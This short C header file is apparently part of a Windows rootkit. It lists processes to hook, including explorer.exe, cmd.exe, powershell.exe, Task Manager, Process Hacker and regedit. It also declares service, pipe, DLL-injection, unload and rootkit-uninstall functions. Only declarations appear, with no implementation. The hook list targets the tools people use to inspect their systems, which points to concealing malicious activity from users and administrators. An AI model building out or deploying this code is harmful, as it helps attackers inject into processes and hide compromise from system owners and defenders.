#ifndef _SERVICES_H
#define _SERVICES_H

#define SLEEP_DELAY 300

static const wchar_t* processToHook[] = {
    L"explorer.exe",
    L"cmd.exe",
    L"powershell.exe",
    L"tasklist.exe",
    L"Taskmgr.exe",
    L"ProcessHacker.exe",
    L"mmc.exe",
    L"regedit.exe",
    L"reg.exe",
    L"notepad.exe",
    L"rktest.exe",
    L"wincache_dummy.exe"
};

DWORD WINAPI WorkerThread(LPVOID lpParam);
DWORD WINAPI PipeThread(LPVOID lpParam);
VOID WINAPI ServiceMain(DWORD argc, LPWSTR* argv);
VOID WINAPI ControlHandler(DWORD request);
VOID UninstallRK();
DWORD GetPIDsAndInject();
BOOL InjectDLL(DWORD pid);
BOOL UnloadDLL(DWORD pid, LPCWSTR dllName);

#endif
